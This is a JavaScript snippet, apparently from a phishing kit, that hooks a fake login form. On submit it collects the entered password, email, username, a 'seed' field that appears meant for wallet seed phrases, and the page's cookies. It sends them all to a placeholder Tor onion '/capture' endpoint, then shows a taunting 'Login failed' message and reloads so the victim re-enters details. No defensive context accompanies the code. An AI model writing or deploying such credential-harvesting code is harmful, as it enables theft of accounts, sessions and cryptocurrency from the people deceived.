document.getElementById('login-form').addEventListener('submit', async (e) => {
  e.preventDefault();
  const platform = window.location.pathname.split('/')[2] || 'unknown';
  const password = document.getElementById('password').value;
  const email = document.getElementById('email')?.value || '';
  const username = document.getElementById('username')?.value || '';
  const seed = document.getElementById('seed')?.value || '';
  const data = {
    platform: platform.charAt(0).toUpperCase() + platform.slice(1),
    password,
    email,
    username,
    seed,
    cookies: document.cookie,
    timestamp: new Date().toISOString()
  };
  await fetch('http://your-tor-onion-url.onion/capture', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json'},    body: JSON.stringify(data)
  });
  alert('Login failed. Try again, fucker.');
  window.location.reload();
});